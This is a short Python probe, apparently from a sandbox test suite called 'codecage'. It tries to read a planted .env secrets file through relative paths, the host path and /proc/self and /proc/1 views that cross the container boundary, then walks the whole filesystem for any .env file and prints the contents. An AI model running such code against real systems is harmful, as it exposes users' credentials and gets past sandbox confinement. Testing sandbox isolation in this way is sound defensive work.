# Attack: read the .env file of the project the agent works in. codecage
# planted a .env with a fake key in a host folder and started the runtime
# client from that folder. The program tries relative paths, the absolute host
# path, the /proc views of the working directory, and a bounded walk of the
# whole file system for any file named .env.
import json
import os
import sys

ctx = json.load(sys.stdin)
host_dir = ctx["hostDir"]
paths = [
    ".env",
    "../.env",
    "../../.env",
    host_dir.rstrip("/") + "/.env",
    "/proc/self/cwd/.env",
    "/proc/1/cwd/.env",
    "/proc/1/root" + host_dir.rstrip("/") + "/.env",
]
for p in paths:
    try:
        with open(p, "rb") as f:
            data = f.read(4096)
        print("OPEN read " + p)
        print(data.decode("utf8", "replace"))
    except OSError as e:
        print("SHUT " + p + " " + (e.strerror or type(e).__name__))

seen = 0
for root, dirs, files in os.walk("/", topdown=True):
    dirs[:] = [d for d in dirs if os.path.join(root, d) not in ("/proc", "/sys", "/dev")]
    seen += len(files)
    if seen > 50000:
        print("INFO walk stopped after 50000 files")
        break
    if ".env" in files:
        p = os.path.join(root, ".env")
        try:
            with open(p, "rb") as f:
                print("OPEN found " + p)
                print(f.read(4096).decode("utf8", "replace"))
        except OSError:
            print("INFO unreadable " + p)
print("DONE")
